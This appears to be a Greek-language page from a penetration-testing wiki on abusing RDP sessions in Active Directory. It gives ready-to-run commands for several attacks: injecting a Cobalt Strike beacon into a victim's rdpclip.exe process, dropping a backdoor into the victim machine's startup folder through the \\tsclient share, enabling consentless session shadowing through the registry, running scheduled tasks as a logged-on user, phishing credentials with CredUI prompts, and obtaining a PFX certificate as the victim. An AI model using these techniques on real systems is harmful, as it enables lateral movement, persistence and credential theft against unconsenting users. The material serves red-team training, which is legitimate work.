# <span class="translation-source-anchor" id="rdp-sessions-abuse"></span>Κατάχρηση συνεδριών RDP

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="rdp-process-injection"></span>Έγχυση διεργασίας RDP

Αν η **εξωτερική ομάδα** έχει **πρόσβαση RDP** σε έναν **υπολογιστή** στον τρέχοντα τομέα, ένας εισβολέας που παραβιάζει αυτόν τον υπολογιστή μπορεί να περιμένει να συνδεθεί ένα μέλος της ομάδας.

Μόλις ο χρήστης συνδεθεί μέσω RDP, ο **εισβολέας μπορεί να μεταπηδήσει στη συνεδρία αυτού του χρήστη** και να καταχραστεί τα δικαιώματά του στον εξωτερικό τομέα.

```bash
# Supposing the group "External Users" has RDP access in the current domain
## Find which computers they can access
## The easiest way would be with bloodhound, but you could also run:
Get-DomainGPOUserLocalGroupMapping -Identity "External Users" -LocalGroup "Remote Desktop Users" | select -expand ComputerName
#or
Find-DomainLocalGroupMember -GroupName "Remote Desktop Users" | select -expand ComputerName

# Then, compromise the listed machines, and wait til someone from the external domain logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local
## From that beacon you can just run powerview modules interacting with the external domain as that user
```

Δείτε **άλλους τρόπους υποκλοπής συνεδριών με άλλα εργαλεία** [**σε αυτήν τη σελίδα.**](../../network-services-pentesting/pentesting-rdp.md#session-stealing)

## <span class="translation-source-anchor" id="cross-session-authentication-relay"></span>Αναμετάδοση ελέγχου ταυτότητας μεταξύ συνεδριών

Μια **ενεργή συνεδρία κονσόλας ή RDP** που ανήκει σε χρήστη άλλου τομέα αποτελεί επίσης ένα στοιχείο προς διερεύνηση, όταν έχετε κέλυφος με χαμηλότερα δικαιώματα στον ίδιο υπολογιστή. Η ενεργοποίηση DCOM μεταξύ συνεδριών μπορεί να προκαλέσει έλεγχο ταυτότητας από έναν κατάλληλο διακομιστή COM σε εκείνη την αλληλεπιδραστική συνεδρία, ενώ εργαλεία όπως τα RemotePotato0 ή KrbRelay μπορούν να καταγράψουν ή να αναμεταδώσουν αυτόν τον έλεγχο ταυτότητας. Ο συνδεδεμένος χρήστης δεν χρειάζεται να είναι διαχειριστής τομέα: ένα δικαίωμα καταλόγου περιορισμένου εύρους, όπως η άδεια ανάγνωσης ενός διαχειριζόμενου κωδικού πρόσβασης gMSA, μπορεί να αρκεί για περαιτέρω μεταπήδηση.<sup>[[6]](#references)[[7]](#references)[[9]](#references)</sup>

Ξεκινήστε με το αναγνωριστικό συνεδρίας και την ταυτότητα από τις εντολές `query user`, `qwinsta` ή την υπάρχουσα απογραφή συνεδριών του winPEAS. Αντιμετωπίστε τα ως **υποψηφιότητες**, όχι ως απόδειξη διαδρομής αναμετάδοσης. Σημασία έχουν η κλάση COM, τα επίπεδα πλαστοπροσωπίας και ελέγχου ταυτότητας, η προσβασιμότητα της συνεδρίας, η δρομολόγηση μέσω τείχους προστασίας/OXID, οι προστασίες του πρωτοκόλλου-στόχου και τα πραγματικά δικαιώματα της συνδεδεμένης αρχής ασφαλείας. Το KrbRelay τεκμηριώνει παραδείγματα μεταξύ συνεδριών για LDAP, HTTP, SMB και NTLM, αλλά αυτές οι διαδρομές εξαρτώνται από την έκδοση και τη διαμόρφωση. Η σύνδεση καναλιού LDAP αποτελεί ένα ακόμη εμπόδιο αναμετάδοσης από την πλευρά του στόχου. Ειδικότερα, το έργο RemotePotato0 σημειώνει ότι το αρχικό σενάριο εκμετάλλευσής του από RPC σε LDAP διορθώθηκε το 2022· μην συμπεραίνετε ότι η αναμετάδοση LDAP πέτυχε μόνο και μόνο επειδή είναι ορατή μια συνεδρία.<sup>[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)</sup>

## RDPInception

Αν ένας χρήστης συνδεθεί μέσω **RDP σε έναν υπολογιστή** όπου ένας **εισβολέας** τον **περιμένει** , ο εισβολέας θα μπορεί να **εισαγάγει ένα beacon στη συνεδρία RDP του χρήστη** και, αν το **θύμα είχε προσαρτήσει τη μονάδα δίσκου του** κατά τη σύνδεση μέσω RDP, ο **εισβολέας θα μπορούσε να αποκτήσει πρόσβαση σε αυτήν**.

Σε αυτήν την περίπτωση, θα μπορούσατε απλώς να **παραβιάσετε** τον **αρχικό υπολογιστή** του **θύματος** , γράφοντας μια **κερκόπορτα** στον **φάκελο εκκίνησης**.

```bash
# Wait til someone logs in:
net logons
Logged on users at \\localhost:
EXT\super.admin

# With cobalt strike you could just inject a beacon inside of the RDP process
beacon> ps
 PID   PPID  Name                         Arch  Session     User
 ---   ----  ----                         ----  -------     -----
 ...
 4960  1012  rdpclip.exe                  x64   3           EXT\super.admin

beacon> inject 4960 x64 tcp-local

# There's a UNC path called tsclient which has a mount point for every drive that is being shared over RDP.
## \\tsclient\c is the C: drive on the origin machine of the RDP session
beacon> ls \\tsclient\c

 Size     Type    Last Modified         Name
 ----     ----    -------------         ----
          dir     02/10/2021 04:11:30   $Recycle.Bin
          dir     02/10/2021 03:23:44   Boot
          dir     02/20/2021 10:15:23   Config.Msi
          dir     10/18/2016 01:59:39   Documents and Settings
          [...]

# Upload backdoor to startup folder
beacon> cd \\tsclient\c\Users\<username>\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup
beacon> upload C:\Payloads\pivot.exe
```

## <span class="translation-source-anchor" id="shadow-rdp"></span>Σκιώδης λειτουργία RDP

Αν είστε **τοπικός διαχειριστής** σε έναν υπολογιστή όπου το θύμα έχει ήδη μια **ενεργή συνεδρία RDP**, ενδέχεται να μπορείτε να **προβάλετε ή να ελέγξετε αυτήν την επιφάνεια εργασίας χωρίς να υποκλέψετε τον κωδικό πρόσβασης ή να κάνετε απόρριψη της LSASS**.<sup>[[1]](#references)</sup>

Αυτό εξαρτάται από την πολιτική **σκίασης των Υπηρεσιών απομακρυσμένης επιφάνειας εργασίας** , η οποία αποθηκεύεται εδώ:<sup>[[2]](#references)</sup><sup>[[3]](#references)</sup>

```text
HKLM\Software\Policies\Microsoft\Windows NT\Terminal Services\Shadow
```

Ενδιαφέρουσες τιμές:

- `0`: Disabled
- `1`: `EnableInputNotify` (έλεγχος, απαιτείται έγκριση χρήστη)
- `2`: `EnableInputNoNotify` (έλεγχος, **χωρίς έγκριση χρήστη**)
- `3`: `EnableNoInputNotify` (μόνο προβολή, απαιτείται έγκριση χρήστη)
- `4`: `EnableNoInputNoNotify` (μόνο προβολή, **χωρίς έγκριση χρήστη**)

```cmd
:: Check the policy
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow

:: Enable interaction without consent
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows NT\Terminal Services" /v Shadow /t REG_DWORD /d 2 /f

:: Enumerate sessions and shadow the target one
quser /server:<HOST>
mstsc /v:<HOST> /shadow:<SESSION_ID> /control /noconsentprompt /prompt
```

Αυτό είναι ιδιαίτερα χρήσιμο όταν ένας προνομιούχος χρήστης που συνδέθηκε μέσω RDP άφησε ανοιχτή μια ξεκλείδωτη επιφάνεια εργασίας, συνεδρία KeePass, κονσόλα MMC, συνεδρία προγράμματος περιήγησης ή κέλυφος διαχειριστή.

## <span class="translation-source-anchor" id="scheduled-tasks-as-logged-on-user"></span>Προγραμματισμένες εργασίες ως συνδεδεμένος χρήστης

Αν είστε **τοπικός διαχειριστής** και ο χρήστης-στόχος **είναι συνδεδεμένος αυτήν τη στιγμή**, ο Χρονοπρογραμματιστής εργασιών μπορεί να εκκινήσει κώδικα **ως αυτός ο χρήστης χωρίς τον κωδικό πρόσβασής του**.<sup>[[1]](#references)</sup><sup>[[4]](#references)</sup>

Έτσι, η υπάρχουσα περίοδος σύνδεσης του θύματος μετατρέπεται σε μέσο εκτέλεσης:

```cmd
schtasks /create /S <HOST> /RU "<DOMAIN\\user>" /SC ONCE /ST 00:00 /TN "Updater" /TR "cmd.exe /c whoami > C:\\Windows\\Temp\\whoami.txt"
schtasks /run /S <HOST> /TN "Updater"
```

Notes:

- Αν ο χρήστης **δεν είναι συνδεδεμένος**, τα Windows συνήθως απαιτούν τον κωδικό πρόσβασής του για τη δημιουργία εργασίας που εκτελείται ως αυτός.
- Αν ο χρήστης **είναι συνδεδεμένος**, η εργασία μπορεί να επαναχρησιμοποιήσει το υπάρχον περιβάλλον σύνδεσης.
- Αυτός είναι ένας πρακτικός τρόπος εκτέλεσης ενεργειών γραφικού περιβάλλοντος ή εκκίνησης εκτελέσιμων αρχείων μέσα στη συνεδρία του θύματος, χωρίς να αγγίξετε το LSASS.

## <span class="translation-source-anchor" id="credui-prompt-abuse-from-the-victim-session"></span>Κατάχρηση του CredUI από τη συνεδρία του θύματος

Μόλις μπορέσετε να εκτελέσετε κώδικα **μέσα στην αλληλεπιδραστική επιφάνεια εργασίας του θύματος** (για παράδειγμα μέσω **Shadow RDP** ή **προγραμματισμένης εργασίας που εκτελείται ως αυτός ο χρήστης**), μπορείτε να εμφανίσετε ένα **πραγματικό παράθυρο προτροπής διαπιστευτηρίων των Windows** χρησιμοποιώντας τα API του CredUI και να υποκλέψετε τα διαπιστευτήρια που εισάγει το θύμα.<sup>[[1]](#references)</sup>

Σχετικά API:

- `CredUIPromptForWindowsCredentials`
- `CredUnPackAuthenticationBuffer`

Τυπική ροή:

1. Εκκινήστε ένα εκτελέσιμο αρχείο στη συνεδρία του θύματος.
2. Εμφανίστε ένα παράθυρο προτροπής ελέγχου ταυτότητας τομέα με την εταιρική ταυτότητα του τρέχοντος τομέα.
3. Αποσυσκευάστε το επιστρεφόμενο buffer ελέγχου ταυτότητας.
4. Επικυρώστε τα διαπιστευτήρια που δόθηκαν και, προαιρετικά, συνεχίστε να εμφανίζετε προτροπές μέχρι να εισαχθούν έγκυρα διαπιστευτήρια.

Αυτό είναι χρήσιμο για **ηλεκτρονικό ψάρεμα στον ίδιο τον υπολογιστή** , επειδή το παράθυρο προτροπής εμφανίζεται μέσω των τυπικών API των Windows και όχι μέσω μιας πλαστής φόρμας HTML.

## <span class="translation-source-anchor" id="requesting-a-pfx-in-the-victim-context"></span>Αίτημα PFX στο περιβάλλον του θύματος

Το ίδιο μέσο **προγραμματισμένης εργασίας ως χρήστη** μπορεί να χρησιμοποιηθεί για την αίτηση **πιστοποιητικού/PFX ως του συνδεδεμένου θύματος**. Αυτό το πιστοποιητικό μπορεί αργότερα να χρησιμοποιηθεί για **έλεγχο ταυτότητας στο AD** ως αυτός ο χρήστης, αποφεύγοντας εντελώς την υποκλοπή κωδικών πρόσβασης.<sup>[[1]](#references)</sup><sup>[[5]](#references)</sup>

Γενική ροή:

1. Αποκτήστε **δικαιώματα τοπικού διαχειριστή** σε έναν υπολογιστή όπου είναι συνδεδεμένο το θύμα.
2. Εκτελέστε τη λογική εγγραφής/εξαγωγής ως το θύμα, χρησιμοποιώντας μια **προγραμματισμένη εργασία**.
3. Εξαγάγετε το **PFX** που προκύπτει.
4. Χρησιμοποιήστε το PFX για PKINIT / έλεγχο ταυτότητας AD βάσει πιστοποιητικού.

Δείτε τις σελίδες AD CS για περαιτέρω κατάχρηση:

{{#ref}}
ad-certificates/account-persistence.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [SensePost - Από επίπεδα δίκτυα σε κλειδωμένους τομείς με μοντέλα διαβάθμισης](https://sensepost.com/blog/2026/from-flat-networks-to-locked-up-domains-with-tiering-models/)
- [2] [Microsoft Learn – επιλογές shadow-session του `mstsc`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/mstsc)
- [3] [NetExec - αίτημα PR #465 για το πρόσθετο Shadow RDP](https://github.com/Pennyw0rth/NetExec/pull/465)
- [4] [NetExec - μονάδα schtask_as](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/schtask_as.py)
- [5] [NetExec - αίτημα PR #908 για λήψη PFX μέσω προγραμματισμένης εργασίας](https://github.com/Pennyw0rth/NetExec/pull/908)
- [6] [RemotePotato0 - ενεργοποίηση DCOM μεταξύ περιόδων λειτουργίας και τρέχοντες περιορισμοί](https://github.com/antonioCoco/RemotePotato0)
- [7] [KrbRelay - παραδείγματα αναμετάδοσης μεταξύ περιόδων λειτουργίας και απαιτήσεις CLSID](https://github.com/cube0x0/KrbRelay)
- [8] [Microsoft - εντολή query session](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/query-session)
- [9] [Microsoft - χαρακτηριστικό ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [10] [Microsoft - σύνδεση καναλιού LDAP και προστασία από αναμετάδοση](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding)

{{#include ../../banners/hacktricks-training.md}}
